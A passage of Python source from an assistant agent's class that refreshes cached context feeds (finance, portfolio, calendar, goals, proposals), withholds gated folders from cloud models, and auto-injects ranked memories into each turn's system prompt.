        compose sub-millisecond on the common cache-hit path. Fail-open: any
        error leaves the prior cache untouched and never breaks a chat turn.

        Uses ``period="all"`` so the block always reflects the full ledger the
        user actually owns (the "records since 2016" coverage is the exact fact
        the agent used to get wrong); per-period spend is available on demand via
        the ``finance_summary`` tool.
        """
        # Defensive attribute access (two-layer convention): the fields are
        # initialised in __init__, but partial constructions (Agent.__new__ in
        # tests, future refactors) may skip it — never crash a compose over a
        # missing optional attr.
        ledger = getattr(self, "_finance_ledger", None)
        if ledger is None:
            return
        import time as _time

        now = _time.monotonic()
        if (
            getattr(self, "_finance_summary_cache", None) is not None
            and (now - getattr(self, "_finance_summary_ts", 0.0)) < 90.0
        ):
            return
        try:
            from agntspace.finance.summary import build_spend_summary

            summary = await build_spend_summary(ledger, period="all", top_n=5)
            self._finance_summary_cache = summary if isinstance(summary, dict) else None
            self._finance_summary_ts = now
        except Exception:
            log.debug("finance summary refresh failed (non-fatal)", exc_info=True)

    async def _refresh_portfolio_summary(self) -> None:
        """Refresh the cached portfolio summary feeding ``# Investments``.

        Mirrors ``_refresh_finance_summary`` (async aiosqlite read, TTL-gated,
        fail-open) and calls ``build_portfolio_summary`` — the SAME helper the
        route and the ``portfolio_summary`` tool use, so the ambient figure and
        the answered figure cannot diverge (Rule 25 shared-path).

        ``as_of`` is today in the USER's zone, not UTC: what a portfolio is
        worth is a calendar fact about their wall clock.

        TTL is 300s, longer than finance's 90s, because a valuation run walks
        positions x prices x fx x lots. Staleness is harmless here in a way it
        would not be elsewhere: every figure in the dict carries its own
        ``as_of``, so a cached block states the date it was true for rather
        than implying it is true now.
        """
        ledger = getattr(self, "_investor_ledger", None)
        engine = getattr(self, "_investor_engine", None)
        if ledger is None or engine is None:
            return
        import time as _time

        now = _time.monotonic()
        if (
            getattr(self, "_portfolio_summary_cache", None) is not None
            and (now - getattr(self, "_portfolio_summary_ts", 0.0)) < 300.0
        ):
            return
        try:
            from agntspace.infra.timezone import local_today
            from agntspace.investor.summary import build_portfolio_summary

            summary = await build_portfolio_summary(
                ledger,
                getattr(self, "_investor_prices", None),
                engine,
                fx=getattr(self, "_investor_fx", None),
                lots=getattr(self, "_investor_lots", None),
                valuations=getattr(self, "_investor_valuations", None),
                as_of=local_today(),
                top_n=5,
            )
            if isinstance(summary, dict):
                # The journal's attention queue rides along on the SAME cache
                # rather than getting its own refresh path: a tripped falsifier
                # the agent cannot see is a journal that has already died.
                thesis = getattr(self, "_investor_thesis", None)
                if thesis is not None:
                    try:
                        summary["thesis_attention"] = await thesis.attention(
                            today=local_today()
                        )
                    except Exception:  # noqa: BLE001 — never break a compose
                        log.debug("thesis attention unavailable", exc_info=True)
            self._portfolio_summary_cache = summary if isinstance(summary, dict) else None
            self._portfolio_summary_ts = now
        except Exception:
            log.debug("portfolio summary refresh failed (non-fatal)", exc_info=True)

    async def _refresh_focus_summary(self) -> None:
        """Refresh the cached focus summary feeding the ``# Focus`` prompt block.

        Mirrors ``_refresh_finance_summary`` (async aiosqlite read, TTL-gated,
        fail-open). TTL is 30s rather than 90s because this block asserts
        something the user can see on their own screen — "you're in a session"
        going stale reads as the agent being confused, where a 90s-old spend
        figure reads as nothing at all. Exact elapsed time is never the block's
        job; the ``focus_summary`` tool answers that.

        ``summary()`` reconciles first (finalizing a timer that ran out while
        nobody watched), which is the service's designed read behaviour — the
        same thing any ``GET /api/focus/active`` does.
        """
        focus = getattr(self, "_focus_service", None)
        if focus is None:
            return
        import time as _time

        now = _time.monotonic()
        if (
            getattr(self, "_focus_summary_cache", None) is not None
            and (now - getattr(self, "_focus_summary_ts", 0.0)) < 30.0
        ):
            return
        try:
            summary = await focus.summary()
            self._focus_summary_cache = summary if isinstance(summary, dict) else None
            self._focus_summary_ts = now
        except Exception:
            log.debug("focus summary refresh failed (non-fatal)", exc_info=True)

    async def _refresh_workflow_runs(self) -> None:
        """Refresh the cached attention read feeding the ``# Workflow Runs``
        block (WFL1-03). Mirrors ``_refresh_focus_summary``: async, TTL-gated,
        fail-open. It reads ``WorkflowRunService.attention()``, the same
        standing the run page and ``get_workflow_run`` show, so the agent's
        ambient view and its tool answers cannot disagree (Rule 25). 60 s: a
        step takes minutes, and anything finer is a ``get_workflow_run`` call.
        """
        svc = getattr(self, "_workflow_runs_service", None)
        if svc is None:
            return
        import time as _time

        now = _time.monotonic()
        if (
            getattr(self, "_workflow_runs_cache", None) is not None
            and (now - getattr(self, "_workflow_runs_ts", 0.0)) < 60.0
        ):
            return
        try:
            summary = await svc.attention()
            self._workflow_runs_cache = summary if isinstance(summary, dict) else None
            self._workflow_runs_ts = now
        except Exception:
            log.debug("workflow runs refresh failed (non-fatal)", exc_info=True)

    async def _refresh_calendar_snapshot(self) -> None:
        """Refresh the cached snapshot feeding the ``# Calendar`` prompt block.

        Mirrors ``_refresh_focus_summary`` (async read, TTL-gated, fail-open),
        and reads through the SAME ``build_calendar_snapshot`` helper the
        ``list_calendar_events`` tool and the morning briefing use — so the
        agent's ambient view and its tool answers cannot disagree (Rule 25).

        Two days wide (today + tomorrow), because that is the horizon a person
        expects an assistant to hold in its head; anything further is a
        question, and a question calls the tool. A 5-minute TTL is generous:
        unlike the focus timer, a calendar day doesn't change second to second.
        """
        store = getattr(self, "_calendar_store", None)
        if store is None:
            return
        import time as _time

        now = _time.monotonic()
        if (
            getattr(self, "_calendar_snapshot_cache", None) is not None
            and (now - getattr(self, "_calendar_snapshot_ts", 0.0)) < 300.0
        ):
            return
        try:
            from agntspace.integrations.calendar_store import build_calendar_snapshot

            snapshot = await build_calendar_snapshot(store, days=2)
            self._calendar_snapshot_cache = snapshot if isinstance(snapshot, dict) else None
            self._calendar_snapshot_ts = now
        except Exception:
            log.debug("calendar snapshot refresh failed (non-fatal)", exc_info=True)

    def _read_open_loops(self) -> str | None:
        """Read the open-loops store body (mtime-gated) for the ambient
        ``# Open Loops`` prompt block.

        Cheap single-file read of ``memory/open-loops.md`` — returns the
        markdown body WITHOUT frontmatter, or ``None`` when the store is
        absent/empty. Unlike the finance/proposals feeds this is fast enough
        to run inline in the sync ``_gather_volatile_kwargs`` (mtime-gated so a
        cache hit is a single ``stat()``). Fail-open — NEVER raises into a
        compose; on any error the prior cache stands.
        """
        try:
            vault = getattr(self, "_vault", None)
            if vault is None or not getattr(vault, "paths", None):
                return getattr(self, "_open_loops_cache", None)
            path = vault.paths.resolve("memory/open-loops.md")
            if not path.is_file():
                self._open_loops_cache = None
                self._open_loops_mtime = 0.0
                return None
            mtime = path.stat().st_mtime
            if (
                getattr(self, "_open_loops_cache", None) is not None
                and mtime == getattr(self, "_open_loops_mtime", 0.0)
            ):
                return self._open_loops_cache
            text = path.read_text(encoding="utf-8")
            # Strip YAML frontmatter (--- … ---) — render_open_loops_block wants
            # the body; the store always writes a frontmatter header.
            if text.startswith("---"):
                end = text.find("\n---", 3)
                if end != -1:
                    nl = text.find("\n", end + 1)
                    text = text[nl + 1:] if nl != -1 else ""
            body = text.strip()
            self._open_loops_cache = body or None
            self._open_loops_mtime = mtime
            return self._open_loops_cache
        except Exception:
            log.debug("open-loops read failed (non-fatal)", exc_info=True)
            return getattr(self, "_open_loops_cache", None)

    def _spawn_context_refresh(self) -> None:
        """Fire-and-forget refresh of the cached ambient-context feeds
        (finance summary, pending proposals, active goals).

        MEASURED on the production vault (2026-07-02): the finance
        aggregation costs ~1.5s at 5,476 txns and the proposals walk ~0.8s
        cold. Awaiting them inside ``_compose_system_prompt`` stalled a chat
        turn by up to ~2s at every TTL expiry — so the refreshes run as a
        background task instead: the CURRENT turn composes from the existing
        cache (or without the block, on the very first turn) and the NEXT
        turn sees fresh data. Single-flight: a still-running refresh task is
        never duplicated. Each inner refresh is TTL-gated + fail-open, so
        the spawned task is a no-op when everything is fresh.
        """
        task = getattr(self, "_ctx_refresh_task", None)
        if task is not None and not task.done():
            return

        async def _run() -> None:
            await self._refresh_finance_summary()
            await self._refresh_portfolio_summary()
            await self._refresh_focus_summary()
            await self._refresh_workflow_runs()
            await self._refresh_calendar_snapshot()
            await self._refresh_pending_proposals()
            await self._refresh_active_goals()
            await self._refresh_workspace_map()

        try:
            self._ctx_refresh_task = asyncio.create_task(_run())
        except RuntimeError:
            # No running loop (sync caller in tests) — caches stay as-is.
            pass

    async def _refresh_workspace_map(self) -> None:
        """Refresh the cached ``# Workspace Map``: documents per vault area
        from the search index (``VaultSearch.count_by_area``) with the labels
        and tools of ``_meta/workspace-map``. Off-turn, 10-minute TTL,
        fail-open: when the index cannot be read the block is left out rather
        than shown with zeros."""
        import time as _time

        now = _time.monotonic()
        if self._workspace_map_cache is not None and (now - self._workspace_map_ts) < 600.0:
            return
        search = getattr(getattr(self, "_tool_executor", None), "_search", None)
        if search is None or not hasattr(search, "count_by_area"):
            return
        try:
            from agntspace.infra.timezone import now_local
            from agntspace.memory.workspace_map import build_workspace_map

            config = None
            if self._skill_loader is not None:
                config = self._skill_loader.load_skill_config_file("workspace-map", "map.yaml")
            counts = await search.count_by_area()
            self._workspace_map_cache = build_workspace_map(counts, config, now_local().strftime("%Y-%m-%d %H:%M"))
            self._workspace_map_ts = now
        except Exception:
            log.debug("workspace map refresh failed (non-fatal)", exc_info=True)

    async def _refresh_active_goals(self) -> None:
        """Refresh the cached active-goals list feeding ``# Active Goals``.

        The gather does up to ~17 small file reads (list + metric +
        milestones per goal). That's far past the sub-millisecond budget of
        ``_gather_volatile_kwargs``, so it runs here — off-turn, in a worker
        thread, TTL 60s — and the compose path reads ``_active_goals_cache``.
        """
        if getattr(self, "_coach", None) is None:
            return
        import time as _time

        now = _time.monotonic()
        if (
            getattr(self, "_active_goals_cache", None) is not None
            and (now - getattr(self, "_active_goals_ts", 0.0)) < 60.0
        ):
            return
        try:
            goals = await asyncio.to_thread(self._gather_active_goals)
            self._active_goals_cache = goals
            self._active_goals_ts = now
        except Exception:
            log.debug("active goals refresh failed (non-fatal)", exc_info=True)

    async def _refresh_pending_proposals(self) -> None:
        """Refresh the cached pending-proposals counts feeding the ambient
        'Pending user review' line.

        Mirrors ``_refresh_finance_summary``: async (17 substrate loaders in
        worker threads), TTL-gated (300s — proposals change on heartbeat
        cadence, not per turn), fail-open. Counts come from the SAME
        ``aggregate_pending_proposals`` the /proposals page and the
        ``list_pending_proposals`` tool use (Rule 20 — one count everywhere).
        """
        state = getattr(self, "_app_state", None)
        if state is None:
            return
        import time as _time

        now = _time.monotonic()
        if (
            getattr(self, "_pending_proposals_cache", None) is not None
            and (now - getattr(self, "_pending_proposals_ts", 0.0)) < 300.0
        ):
            return
        try:
            from agntspace.api.routes.proposals import aggregate_pending_proposals

            agg = await aggregate_pending_proposals(
                vault=getattr(state, "vault", None) or self._vault,
                graph=getattr(state, "knowledge_graph", None),
                dispatch_state=getattr(state, "dispatch_state", None),
                research_store=getattr(state, "research_proposal_store", None),
                semantics=getattr(state, "proposal_semantics", None),
            )
            self._pending_proposals_cache = {
                "total": agg.get("total", 0),
                "by_kind": agg.get("by_kind", {}),
            }
            self._pending_proposals_ts = now
        except Exception:
            log.debug("pending proposals refresh failed (non-fatal)", exc_info=True)

    def _gather_active_goals(self) -> list[dict] | None:
        """Active goals + real progress numbers for the '# Active Goals' block.

        Sync (coach reads are local files), capped at 8 goals so the block
        stays bounded. Per-goal metric/milestone lookups fail soft — a goal
        without a metric just renders without a percentage.
        """
        coach = getattr(self, "_coach", None)
        if coach is None:
            return None
        try:
            rows = coach.list_goals(status_filter="active")
        except Exception:
            return None
        if not isinstance(rows, list) or not rows:
            return None
        out: list[dict] = []
        for r in rows[:8]:
            if not isinstance(r, dict):
                continue
            g = {
                "slug": r.get("slug"),
                "title": r.get("title"),
                "status": r.get("status"),
                "target_date": r.get("target_date"),
            }
            slug = r.get("slug")
            if slug:
                try:
                    mp = coach.metric_progress(slug)
                    if isinstance(mp, dict) and mp.get("percent") is not None:
                        g["metric_percent"] = mp["percent"]
                except Exception:
                    pass
                try:
                    ms = coach.milestones_progress(slug)
                    if isinstance(ms, dict) and ms.get("total"):
                        g["milestones"] = {"done": ms.get("done", 0), "total": ms.get("total")}
                except Exception:
                    pass
            out.append(g)
        return out or None

    def _withhold_gated_context(self, kwargs: dict[str, object]) -> dict[str, str]:
        """Take the prompt blocks whose folder is gated for a cloud model
        out of ``kwargs`` and return ``{block key: gated folder}``.

        Owner decision 2026-11-10 (enforce everywhere): today's journal, the
        task, project and goal lists and the open loops taken from the
        journal went to the model on every turn while ``journal``,
        ``projects`` and ``goals`` were on the default gated list. The ONE
        table of which block reads which folder is
        ``security/gated_sources.CONTEXT_FOLDERS``. Never raises into a
        compose: if the check itself fails, every listed block is withheld."""
        from agntspace.security.gated_sources import (  # noqa: PLC0415
            CONTEXT_FOLDERS,
            filter_context,
        )

        contract = getattr(getattr(self, "_registry", None), "_contract", None)
        try:
            return filter_context(contract, kwargs)
        except Exception:  # noqa: BLE001 - fail closed, never break the turn
            log.warning("gated-context filter failed; withholding every listed block", exc_info=True)
            for key in CONTEXT_FOLDERS:
                if key in kwargs:
                    kwargs[key] = None
            return {key: folders[0] for key, folders in CONTEXT_FOLDERS.items()}

    def _gather_volatile_kwargs(self) -> dict[str, object]:
        """Gather fresh per-turn volatile data for the prompt suffix.

        Returns kwargs dict for ``build_volatile_suffix``. Each input is
        wrapped in ``contextlib.suppress(Exception)`` / try-except so a
        broken downstream service NEVER prevents a chat turn from running —
        worst case is a missing volatile section.

        Synchronous: every dependency here is a fast in-memory read. The
        Sprint β invariant is "compose is sub-millisecond per turn" — keep
        it that way.
        """
        # Type-strict gathering — only accept the expected shape per field.
        # A mocked / broken downstream service that returns a non-string for
        # a string field would crash build_volatile_suffix at string-join
        # time; treating non-conforming returns as "missing" keeps the chat
        # turn alive (mirrors the broader try/except-and-skip pattern used
        # in initialize()).

        # SQL-primary note (Phase 4 read-flip): today's journal + MEMORY.md feed
        # the prompt every turn, but both are O(1) reads of MATERIALIZED files —
        # the read-flip targets O(N) walks, not single-file reads, and MEMORY.md
        # is NOT SQL-derivable (it accumulates approve_memory_updates appends).
        # The materialized-export flavor keeps these files current + faithful, so
        # the system prompt deliberately stays on the file path even when
        # journal_backend="sqlite". See tasks/decisions.md (2026-06-22, 4.3b).
        journal_today: str | None = None
        if self._journal:
            try:
                # entry_text, not get_today().content — rich notes live in
                # their own file and the raw content carries only a
                # ``[[notes/…|label]]`` stub, so the prompt used to ship the
                # note's LABEL and none of its content: the agent knew a note
                # called "need to buy" existed and could not read it
                # (2026-08-06). Still isinstance-checked because this block is
                # type-strict by design — a broken or mocked service returning
                # a non-string must read as "missing", not poison the join.
                text = self._journal.entry_text()
                if isinstance(text, str) and text:
                    journal_today = text
            except Exception:
                pass

        active_tasks: list[dict] | None = None
        if self._task_service:
            try:
                raw_tasks = self._task_service.list_tasks()
                if isinstance(raw_tasks, list):
                    active_tasks = [
                        t for t in raw_tasks
                        if isinstance(t, dict)
                        and t.get("status") not in ("done", "cancelled")
                    ]
                    if not active_tasks:
                        active_tasks = None
            except Exception:
                pass

        active_projects: list[dict] | None = None
        if self._project_service:
            try:
                raw_projects = self._project_service.list_projects()
                if isinstance(raw_projects, list):
                    active_projects = [
                        p for p in raw_projects
                        if isinstance(p, dict)
                        and p.get("status") not in ("completed", "archived")
                    ]
                    if not active_projects:
                        active_projects = None
            except Exception:
                pass

        # Activity context for real-time awareness
        activity_context: str | None = None
        if self._activity and hasattr(self._activity, "get_relationship_context"):
            try:
                ctx = self._activity.get_relationship_context()
                if isinstance(ctx, str) and ctx:
                    activity_context = ctx
            except Exception:
                pass

        # Phase 6E: prediction accuracy so the agent knows how well its
        # model of the user is performing. Pre-Sprint-β this fired once at
        # initialize() time and stayed stale; now it refreshes per turn so
        # the agent sees its accuracy AS IT CHANGES.
        prediction_engine = getattr(self, "_prediction_engine", None)
        if prediction_engine is not None:
            try:
                ps = prediction_engine.stats()
                if isinstance(ps, dict) and ps.get("total_resolved", 0) > 0:
                    accuracy_pct = round((ps.get("accuracy") or 0) * 100)
                    pred_line = (
                        f"Prediction loop: {ps['confirmed']} confirmed, "
                        f"{ps['surprising']} surprising, {ps['pending']} pending. "
                        f"Accuracy: {accuracy_pct}%."
                    )
                    if activity_context:
                        activity_context += "\n" + pred_line
                    else:
                        activity_context = pred_line
            except Exception:
                pass

        # Agent insights nudges — same per-turn refresh story.
        insights_engine = getattr(self, "_insights_engine", None)
        if insights_engine is not None:
            try:
                nudges = insights_engine.get_chat_nudges(max_count=3)
                if isinstance(nudges, str) and nudges:
                    if activity_context:
                        activity_context += "\n\n" + nudges
                    else:
                        activity_context = nudges
            except Exception:
                pass

        # Pending user review (agent-parity batch, 2026-07-02): the unified
        # /proposals inbox count, so the agent can proactively surface
        # "you have N things awaiting review" instead of the user having to
        # discover the inbox. Cache refreshed async in _compose_system_prompt.
        pending = getattr(self, "_pending_proposals_cache", None)
        if isinstance(pending, dict):
            from agntspace.security.gated_sources import visible_proposals
            pending = visible_proposals(getattr(getattr(self, "_registry", None), "_contract", None), pending)
        if isinstance(pending, dict) and pending.get("total"):
            kinds = ", ".join(
                f"{k}: {v}" for k, v in sorted(
                    (pending.get("by_kind") or {}).items(), key=lambda kv: -kv[1]
                )[:4]
            )
            pending_line = (
                f"Pending user review: {pending['total']} proposal(s)"
                + (f" ({kinds})" if kinds else "")
                + ". Surface these when relevant; call list_pending_proposals for details."
            )
            if activity_context:
                activity_context += "\n" + pending_line
            else:
                activity_context = pending_line

        gathered: dict[str, object] = {
            "journal_today": journal_today,
            "active_tasks": active_tasks,
            "active_projects": active_projects,
            "activity_context": activity_context,
            # Refreshed async in _compose_system_prompt just before this runs;
            # None until the first refresh or when no ledger is wired. getattr
            # keeps partial constructions (Agent.__new__) from crashing.
            "finance_summary": getattr(self, "_finance_summary_cache", None),
            "portfolio_summary": getattr(self, "_portfolio_summary_cache", None),
            "focus_summary": getattr(self, "_focus_summary_cache", None),
            # Runs going or failed lately (WFL1-03), cache-read only (60s TTL).
            "workflow_runs": getattr(self, "_workflow_runs_cache", None),
            # Today + tomorrow, refreshed off-turn (5-min TTL). Ambient because
            # "today is your friend's birthday" is something a partner is
            # expected to KNOW, not something the user should have to ask for.
            "calendar_snapshot": getattr(self, "_calendar_snapshot_cache", None),
            # What the vault holds per area and the tools that reach it
            # (ARMS Phase 5), cache-read only, refreshed off-turn.
            "workspace_map": getattr(self, "_workspace_map_cache", None),
            # Cache-read only (60s TTL, refreshed by _spawn_context_refresh):
            # the live gather does ~17 file reads — too slow for this path.
            "active_goals": getattr(self, "_active_goals_cache", None),
            # Ambient open-loops store — inline mtime-gated read (single stat on
            # a cache hit), so "what do I need to buy / do" is always answered
            # from the full list, not just today's journal item (2026-07-04).
            "open_loops_text": self._read_open_loops(),
        }
        # Last, over everything gathered: a block added above later is
        # covered as soon as it is listed in CONTEXT_FOLDERS.
        gathered["withheld_context"] = self._withhold_gated_context(gathered) or None
        return gathered

    # ── Auto memory injection (Session B / P1b) ──
    #
    # Degraded-mode defaults for the per-turn `# Relevant Memories` block.
    # Canonical knobs live in memory-recall/config/auto-injection.yaml so a
    # user can tune top-K / token budget / what-to-include without code
    # changes (Rule 12). Missing/broken YAML → these defaults.
    _AUTO_INJECTION_FALLBACK: dict[str, object] = {  # arch:deterministic — degraded-mode fallback; canonical knobs in memory-recall/config/auto-injection.yaml
        "enabled": True,
        "top_k": 8,
        "max_chars": 4500,
        "per_item_max_chars": 400,
        "min_query_chars": 4,
        "semantic_limit": 8,
        "vault_limit": 8,
        "include_daily": False,
        # C3 abstention: raw-cosine floor on the best attention score in the
        # pool. Below it, the whole block is suppressed (noise, not recall).
        # 0 disables. Calibrated live 2026-07-19 (bge-m3): nonsense queries
        # peak ~0.46, relevant content ~0.70+; see auto-injection.yaml.
        "min_attention_score": 0.50,
    }

    _LOCAL_INJECTION_DEFAULTS: dict[str, object] = {  # arch:deterministic — degraded local-mode budget caps; canonical knobs in auto-injection.yaml `local:`
        "top_k": 3,
        "max_chars": 700,
        "per_item_max_chars": 400,  # the open-loops store packs the answer into one item — it must not be trimmed before the items
        "semantic_limit": 3,
        "vault_limit": 3,
    }

    def _auto_injection_config(self) -> dict:
        """Resolve auto-injection knobs from the memory-recall skill YAML,
        fail-open to ``_AUTO_INJECTION_FALLBACK``. Never raises."""
        cfg = dict(self._AUTO_INJECTION_FALLBACK)
        local_override: dict = {}
        loader = getattr(self, "_skill_loader", None)
        if loader is not None:
            try:
                raw = loader.load_skill_config_file("memory-recall", "auto-injection.yaml")
                block = raw.get("auto_injection") if isinstance(raw, dict) else None
                if isinstance(block, dict):
                    cfg.update({k: block[k] for k in cfg if k in block})
                    lo = block.get("local")
                    if isinstance(lo, dict):
                        local_override = lo
            except Exception:
                log.debug("auto-injection config load failed", exc_info=True)
        # Local mode: a weak local model on modest hardware is overwhelmed by a
        # large prompt — tighten the injection budget so the `# Relevant Memories`
        # block stays small (mode-independent retrieval; only the budget scales).
        # The open-loops store is tiny + high-salience, so a small top_k still
        # surfaces it. YAML `local:` overrides win; else the degraded defaults.
        if getattr(self, "_local_mode", False):
            tight = dict(self._LOCAL_INJECTION_DEFAULTS)
            tight.update({k: local_override[k] for k in tight if k in local_override})
            cfg.update(tight)
        return cfg

    async def _gather_relevant_memories(self, query: str) -> list[dict] | None:
        """Per-turn auto-retrieval keyed on the user message (Session B/P1b).

        Returns a token-budgeted, relevance-ranked list of memory items for
        the volatile-suffix ``# Relevant Memories`` block, or ``None`` when
        disabled / empty / on any failure. **Fail-open — NEVER raises into a
        chat turn.** Reaches the retrieval layers through the ToolExecutor
        (the same graph / search / embeddings / memory-engine the
        query_knowledge tool uses) and the shared fusion ranker, so the
        auto-injected recall and the tool agree on what's relevant.
        """
        try:
            if not query or not isinstance(query, str):
                return None
            te = getattr(self, "_tool_executor", None)
            if te is None:
                return None
            cfg = self._auto_injection_config()
            if not cfg.get("enabled", True):
                return None
            if len(query.strip()) < int(cfg.get("min_query_chars", 4)):
                return None
            # Privacy gate: content under a gated directory must never be
            # auto-injected into cloud-LLM context (owner decision 2026-07-16,
            # enforce-by-exclusion). No-op in local mode. Resolved once here so
            # the item loop below can drop gated file-backed items AND gated
            # graph facts (the latter carry a mode-INDEPENDENT source_gated tag,
            # so the cloud-mode check for them lives here — §9.12).
            _contract = getattr(self._registry, "_contract", None)
            from agntspace.security.gated_sources import GatedSourceCheck
            _cloud_mode = GatedSourceCheck(_contract).cloud()

            # C5 — recency hook: file-backed candidates get a recency signal
            # from their mtime, resolved through the VaultReader (fail-open).
            _reader = getattr(te, "_vault", None)
            _mtime_hook = getattr(_reader, "file_mtime", None) if _reader else None
            # C7 — fusion strategy profile sources (fusion.yaml + the
            # sync-surviving override under the vault root).
            _vault_root = getattr(_reader, "vault_dir", None) if _reader else None
            # C3 — abstention floor (raw cosine). 0 / missing disables.
            _floor_raw = cfg.get("min_attention_score", 0)
            _floor = float(_floor_raw) if isinstance(_floor_raw, (int, float)) and _floor_raw > 0 else None
            # E7 tail — user topic mutes apply ONLY to this ambient path;
            # explicit query tools pass no mute list. Fail-open.
            _mute_topics: list[str] = []
            try:
                from agntspace.memory.mutes import load_memory_mutes
                _mute_topics = load_memory_mutes(_vault_root)
            except Exception:
                _mute_topics = []

            result = await gather_ranked_memories(
                knowledge_graph=getattr(te, "_knowledge_graph", None),
                vault_search=getattr(te, "_search", None),
                vault_embeddings=getattr(te, "_embeddings", None),
                memory_engine=getattr(te, "_memory_engine", None),
                activity_logger=getattr(self, "_activity", None),  # GAP 4 — recent low-importance actions
                query=query,
                top_k=int(cfg.get("top_k", 5)),
                scope="all",
                include_daily=bool(cfg.get("include_daily", False)),
                vault_limit=int(cfg.get("vault_limit", 5)),
                semantic_limit=int(cfg.get("semantic_limit", 5)),
                activity_limit=int(cfg.get("activity_limit", 4)),
                activity_hours=int(cfg.get("activity_hours", 168)),
                path_mtime=_mtime_hook if callable(_mtime_hook) else None,
                abstention_floor=_floor,
                skill_loader=getattr(self, "_skill_loader", None),
                vault_root=_vault_root,
                mute_topics=_mute_topics or None,
            )
            if not result.get("found"):
                return None
            if result.get("abstain"):
                # C3 — nothing in the pool clears the relevance floor: inject
                # NOTHING rather than noise. Visible in the debug trace.
                log.debug(
                    "auto-injection abstained (top_attention=%s < floor=%s)",
                    result.get("top_attention"), _floor,
                )
                return None

            # Token budget: trim each item, cap total — the block lives in
            # the per-turn volatile suffix so it must stay small.
            per_item = int(cfg.get("per_item_max_chars", 240))
            max_chars = int(cfg.get("max_chars", 1200))
            out: list[dict] = []
            eligible: list[dict] = []
            running = 0
            for item in result.get("ranked") or []:
                text = item.get("text")
                if not isinstance(text, str) or not text.strip():
                    continue
                # Drop gated content. vault_search / semantic items carry a
                # file path (detail.path) → the mode-dependent is_gated_for_cloud
                # gate. Graph facts carry no path but a source_gated tag set at
                # ingest (mode-independent) → dropped in cloud mode. Activity
                # logs are neither. (§9.12)
                _detail = item.get("detail") or {}
                _item_path = _detail.get("path") or ""
                if _item_path and _contract is not None and _contract.is_gated_for_cloud(_item_path):
                    continue
                if _detail.get("source_gated") and _cloud_mode:
                    continue
                # RC3 (2026-07-25): drop facts extracted from prose the AGENT
                # wrote — EOD reports, briefings, reflections. Unlike the gate
                # above this is mode-INDEPENDENT and unconditional, because
                # the hazard is not disclosure, it is a compounding loop: the
                # agent writes the EOD, a second LLM pass mines it for
                # "facts", they land here, and they shape tomorrow's EOD. The
                # facts keep their authority and stay fully queryable on
                # demand (query_knowledge, /api/graph) — they are simply not
                # auto-fed back to the author as evidence.
                if _detail.get("agent_authored"):
                    continue
                eligible.append(item)
                t = text.strip()
                if len(t) > per_item:
                    t = t[:per_item].rstrip() + "…"
                if out and running + len(t) > max_chars:
                    # C4 — skip-and-continue: this item doesn't fit, but a
                    # shorter lower-ranked one still might. Never break early.
                    continue
                entry: dict = {"text": t, "source": item.get("source"), "kind": item.get("kind")}
                prov = item.get("provenance")
                if isinstance(prov, str) and prov:
                    entry["provenance"] = prov  # C4 — per-line provenance
                out.append(entry)
                running += len(t)

            if out:
                self._record_retrieval_trace(query, out, eligible,
                                             result.get("sources") or [])
            return out or None
        except Exception:
            log.debug("auto memory injection failed", exc_info=True)
            return None

    def _record_retrieval_trace(
        self, query: str, injected: list[dict], ranked: list[dict], sources: list[str],
    ) -> None:
        """Session C / P2: record what was auto-injected this turn — the
        visible retrieval trace. Stores the last trace for a debug read and
        emits a low-importance ``memory/memory_injected`` activity event so
        the injection is visible in /activity (Rule 13) without flooding the
        decision log. Fail-open — tracing never breaks a chat turn."""
        try:
            candidates = [
                {
                    "rank": it.get("rank"),
                    "score": it.get("score"),
                    "source": it.get("source"),
                    "kind": it.get("kind"),
                    "signals": it.get("signals"),
                    "text": str(it.get("text", ""))[:120],
                }
                for it in ranked
            ]
            top_score = candidates[0]["score"] if candidates else None
            self._last_retrieval_trace = {
                "query": query[:200],
                "injected": len(injected),
                "sources": sources,
                "top_score": top_score,
                "candidates": candidates,
            }
            self._log_activity(
                "memory", "memory_injected",
                f"Auto-injected {len(injected)} memory item(s) for: {query[:80]}",
                {
                    "query": query[:200],
                    "injected": len(injected),
                    "top_score": top_score,
                    "sources": sources,
                    "candidates": candidates[:10],
                },
                importance="low",
            )
        except Exception:
            log.debug("retrieval trace recording failed", exc_info=True)

    def _bot_thread_context(self) -> str:
        """The little the agent needs beyond its persona: the current date/time.
        The user's own words carry the rest; memory is a tool call away."""
        from agntspace.infra.timezone import format_local, now_local
        now = now_local()
        return f"Now: {format_local(now, '%A %Y-%m-%d %H:%M')} ({now.tzname() or 'local time'})."

    async def _compose_system_prompt(
        self, query: str | None = None, *, force_condensed: bool = False,
        quick_reply: bool = False,
    ) -> str:
        """Compose the full system prompt for a single chat turn.

        Sprint β core: combines the cached stable prefix (rebuilt only when
        identity files change) with a freshly-gathered volatile suffix. The
        composed string is also stored on ``self._system_prompt`` for any
        legacy reader (e.g. prediction-hook context truncation at
        ``_fire_prediction_hook``).

        Local mode falls through to the legacy single-string ``_local_system_prompt``
        built at initialize() time — the condensed local prompt format has no
        meaningful stable/volatile split because every section is already
        compressed to essentials.

        ``force_condensed`` (H1, free-model): when True AND not in global local
        mode, build the CONDENSED prompt on-demand from the same cached identity
        inputs — for a non-local agent that resolved a WEAK / small-context
        model (via a free-model slot) which would choke on the full 30-50k
        prompt. Mirrors the local build done at initialize(). Fail-soft: a build
        error degrades to the full prompt rather than crashing the task.

        Cost: O(volatile size) per call (typically a few KB of string concat).
        Stable prefix string identity is preserved between turns so Ollama's
        prefix-cache reuse stays intact.
        """
        # Ambient-context feeds (finance / pending proposals / goals):
        # kick the TTL-gated refresh in the BACKGROUND and compose from the
        # existing caches. Never awaited — the aggregations cost up to ~2s
        # on a large vault (measured 2026-07-02) and compose must stay fast.
        self._spawn_context_refresh()

        if self._local_mode:
            # Input-awareness Phase 2 (2026-06-24): local mode used to FREEZE
            # the prompt here and run NO retrieval (Hole 1) — the agent could
            # not reach the journal / vault / message floor, so "what do I need
            # to buy?" was answered blind. Now we keep the cached identity base
            # (prefix-cache friendly) and append a bounded, query-conditioned
            # `# Relevant Memories` block per turn. Retrieval is mode-independent;
            # fail-open via _gather_relevant_memories (never raises into a turn).
            base = self._local_system_prompt or ""
            # The same gate as the cloud path. In local privacy mode it
            # withholds nothing; when the contract says cloud while this
            # agent runs its local prompt, the contract wins.
            _local_ctx: dict[str, object] = {
                "portfolio_summary": getattr(self, "_portfolio_summary_cache", None),
                "finance_summary": getattr(self, "_finance_summary_cache", None),
                "active_goals": getattr(self, "_active_goals_cache", None),
                "open_loops_text": self._read_open_loops(),
            }
            _local_withheld = self._withhold_gated_context(_local_ctx)
            withheld_block = render_withheld_block(_local_withheld)
            if withheld_block:
